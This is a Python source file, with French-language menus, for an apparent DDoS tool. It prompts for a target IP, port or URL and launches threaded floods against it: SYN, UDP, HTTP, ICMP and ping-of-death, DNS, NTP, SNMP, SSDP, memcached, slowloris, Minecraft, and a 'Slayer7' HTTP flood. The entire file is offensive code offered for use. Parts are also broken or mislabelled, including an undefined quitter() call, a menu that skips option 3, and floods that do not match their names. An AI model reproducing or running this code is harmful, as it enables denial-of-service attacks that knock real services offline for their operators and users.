import socket
import random
import os
import platform
import subprocess
import time
import threading
import requests
import json
import os
import time
from fake_useragent import UserAgent
import re
import uuid
from colorama import init, Fore, Style
import fade
import socket
import random
import threading
import time
from concurrent.futures import ThreadPoolExecutor
import requests
import json
import os
import time
from fake_useragent import UserAgent
import re
import uuid
from colorama import init, Fore, Style
import fade

def afficher_menu():
    print(Fore.RED + """      :::::::::  :::    :::  ::::::::  :::::::::   ::::::::  :::::::::  :::::::::: ::::::::: 
     :+:    :+: :+:    :+: :+:    :+: :+:    :+: :+:    :+: :+:    :+: :+:        :+:    :+: 
    +:+    +:+  +:+  +:+  +:+        +:+    +:+        +:+ +:+    +:+ +:+        +:+    +:+  
   +#+    +:+   +#++:+   +#++:++#++ +#++:++#+      +#++:  +#++:++#:  +#++:++#   +#+    +:+   
  +#+    +#+  +#+  +#+         +#+ +#+               +#+ +#+    +#+ +#+        +#+    +#+    
 #+#    #+# #+#    #+# #+#    #+# #+#        #+#    #+# #+#    #+# #+#        #+#    #+#     
#########  ###    ###  ########  ###         ########  ###    ### ########## #########       """)
    print("---------------------------")
    print(Fore.RED + "1. DDoS Avec Une Ip & Port")
    print("---------------------------")
    print(Fore.RED + "2. DDoS Avec Un Lien")
    print("---------------------------")
    print(Fore.RED + "4. Quitter")

def option1():
    def syn_flood(target, port, threads):
        def _syn_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.close()
                except:
                    pass

        threads = min(threads, 500)  # Limite le nombre de threads à 500 pour éviter la surcharge
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_syn_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def udp_flood(target, port, threads):
        def _udp_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(random._urandom(1024), (target, port))
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_udp_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def http_flood(target, port, threads):
        def _http_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.sendto(("GET /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    s.close()
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_http_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def slayer_4(target, port, threads):
        syn_flood(target, port, threads)
        udp_flood(target, port, threads)
        http_flood(target, port, threads)

    def zeus_flood(target, port, threads):
        def _zeus_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.sendto(("GET /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    time.sleep(random.uniform(0.1, 1))  # Introduire une pause aléatoire
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_zeus_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def nuke_flood(target, port, threads):
        def _nuke_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.sendto(("GET /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    s.sendto(("POST /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    s.sendto(("PUT /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    s.sendto(("DELETE /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                    s.close()
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_nuke_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def ping_death(target, threads):
        def _ping_death():
            try:
                if platform.system().lower() == "windows":
                    ping_command = ["ping", "-n", "100000", "-l", "65500", target]
                else:
                    ping_command = ["ping", "-c", "100000", "-s", "65500", target]

                subprocess.call(ping_command)
            except:
                pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_ping_death)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def icmp_flood(target, threads):
        def _icmp_flood():
            try:
                while True:
                    if platform.system().lower() == "windows":
                        ping_command = ["ping", "-n", "100000", "-l", "65500", target]
                    else:
                        ping_command = ["ping", "-c", "100000", "-s", "65500", target]

                    subprocess.call(ping_command)
            except:
                pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_icmp_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def dns_flood(target, port, threads):
        def _dns_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(("." * random.randint(5, 10) + target).encode(), (target, port))
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_dns_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def ntp_flood(target, port, threads):
        def _ntp_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(b"\x17\x00\x03\x2a" + b"\x00" * 4, (target, port))
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_ntp_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def snmp_flood(target, port, threads):
        def _snmp_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(("GET /" + target + "HTTP/1.1\r\n").encode('ascii'), (target, port))
                    s.sendto(("Host: " + target + "\r\n\r\n").encode('ascii'), (target, port))
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_snmp_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def ssdp_flood(target, port, threads):
        def _ssdp_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(("M-SEARCH * HTTP/1.1\r\n" + "HOST: " + target + ":" + str(port) + "\r\n" + "MAN: \"ssdp:discover\"\r\n" + "MX: 2\r\n" + "ST: ssdp:all\r\n" + "\r\n").encode(), (target, port))
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_ssdp_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def memcached_flood(target, port, threads):
        def _memcached_flood():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.connect((target, port))
                s.send(b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n')
                s.close()
            except:
                pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_memcached_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def slowloris_flood(target, port, threads):
        def _slowloris_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode('ascii'))
                    s.send("User-Agent: {}\r\n".format(random.choice(user_agents)).encode('ascii'))
                    s.send("Accept-language: en-US,en,q=0.5\r\n".encode('ascii'))
                    time.sleep(15)
                    s.close()
                except:
                    pass

        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:104.0) Gecko/20100101 Firefox/104.0",
            "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:92.0) Gecko/20100101 Firefox/92.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 11.0; rv:86.0) Gecko/20100101 Firefox/86.0",
            "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.1",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.9; rv:36.0) Gecko/20100101 Firefox/36.0",
        ]

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_slowloris_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def high_rate_flood(target, port, threads):
        def _high_rate_flood():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.send(b'X' * 1024)
                    s.close()
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_high_rate_flood)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def minecraft_ddos(target, port, threads):
        def _minecraft_ddos():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.send(b'\xFE\x01')
                    s.close()
                except:
                    pass

        threads = min(threads, 500)
        threads_list = []
        for _ in range(threads):
            t = threading.Thread(target=_minecraft_ddos)
            threads_list.append(t)
            t.start()

        for t in threads_list:
            t.join()

    def main_ddos():
        target = input("Entrez l'adresse IP de la cible : ")
        port = int(input("Entrez le port (par défaut, c'est souvent 80 pour HTTP) : "))
        threads = int(input("Entrez le nombre de threads à utiliser (max 500) : "))
        threads = min(threads, 500)  # Limite le nombre de threads à 500

        while True:
            print(Fore.RED + "\nSélectionnez le type d'attaque DDoS :")
            print(Fore.RED + "1. SYN_flood")
            print(Fore.RED + "2. UDP Flood")
            print(Fore.RED + "3. HTTP Flood")
            print(Fore.RED + "4. Zeus Flood")
            print(Fore.RED + "5. Nuke Flood")
            print(Fore.RED + "6. Ping of Death")
            print(Fore.RED + "7. ICMP Flood")
            print(Fore.RED + "8. DNS Flood")
            print(Fore.RED + "9. NTP Flood")
            print(Fore.RED + "10. SNMP Flood")
            print(Fore.RED + "11. SSDP Flood")
            print(Fore.RED + "12. Memcached Flood")
            print(Fore.RED + "13. Slowloris Flood")
            print(Fore.RED + "14. High Rate of Legitimate Requests")
            print(Fore.RED + "15. DDoS Minecraft")
            print(Fore.RED + "16. Slayer 4")
            print(Fore.RED + "0. Quitter")

            choice = input(Fore.BLUE + "--> Votre choix : ")

            if choice == "1":
                syn_flood(target, port, threads)
            elif choice == "2":
                udp_flood(target, port, threads)
            elif choice == "3":
                http_flood(target, port, threads)
            elif choice == "4":
                zeus_flood(target, port, threads)
            elif choice == "5":
                nuke_flood(target, port, threads)
            elif choice == "6":
                ping_death(target, threads)
            elif choice == "7":
                icmp_flood(target, threads)
            elif choice == "8":
                dns_flood(target, port, threads)
            elif choice == "9":
                ntp_flood(target, port, threads)
            elif choice == "10":
                snmp_flood(target, port, threads)
            elif choice == "11":
                ssdp_flood(target, port, threads)
            elif choice == "12":
                memcached_flood(target, port, threads)
            elif choice == "13":
                slowloris_flood(target, port, threads)
            elif choice == "14":
                high_rate_flood(target, port, threads)
            elif choice == "15":
                minecraft_ddos(target, port, threads)
            elif choice == "16":
                slayer_4(target, port, threads)
            elif choice == "0":
                break
            else:
                print(Fore.RED + "Choix invalide. Veuillez sélectionner un numéro de 0 à 16.")

    main_ddos()

def option2():
    class Slayer7:
        def __init__(self, link, rockets_per_second, user_agents_file):
            self.link = link
            self.rockets_per_second = rockets_per_second
            self.user_agents = self.load_user_agents(user_agents_file)

        def load_user_agents(self, user_agents_file):
            with open(user_agents_file, "r") as file:
                return file.readlines()

        def _attack(self):
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((self.extract_domain(), 80))
                    request = self.generate_request()
                    s.sendall(request.encode())
                    time.sleep(1/self.rockets_per_second)  # 100,000 rockets per second!
                    s.close()
                except Exception as e:
                    print(f"Error: {e}")

        def extract_domain(self):
            link = self.link.split("://")[1] if "://" in self.link else self.link
            return link.split("/")[0]

        def generate_request(self):
            return f"GET {self.link} HTTP/1.1\r\nHost: {self.extract_domain()}\r\nUser-Agent: {random.choice(self.user_agents)}\r\nConnection: keep-alive\r\n\r\n"

        def unleash_hell(self):
            with ThreadPoolExecutor(max_workers=self.rockets_per_second) as executor:
                for _ in range(self.rockets_per_second):
                    executor.submit(self._attack)

    # Lien cible
    target_link = input(Fore.RED + "Entrez le lien cible: ")

    # Débit de fusées par seconde
    rockets_per_second = 100000  # 100,000 rockets per second!

    # Fichier d'agents utilisateurs
    user_agents_file = input(Fore.RED + "Entrez le chemin du fichier contenant les agents utilisateurs: ")

    # Lancement de l'attaque Slayer 7
    slayer = Slayer7(target_link, rockets_per_second, user_agents_file)
    slayer.unleash_hell()
    
def option3():
    print("Merci d'avoir utilisé le programme. Au revoir!")

def main():
    while True:
        afficher_menu()
        choix = input(Fore.RED + "Veuillez entrer votre choix (1-4): ")

        if choix == '1':
            option1()
        elif choix == '2':
            option2()
        elif choix == '3':
            option3()
        elif choix == '4':
            quitter()
            break
        else:
            print(Fore.RED + "Choix invalide, veuillez réessayer.")

if __name__ == "__main__":
    main()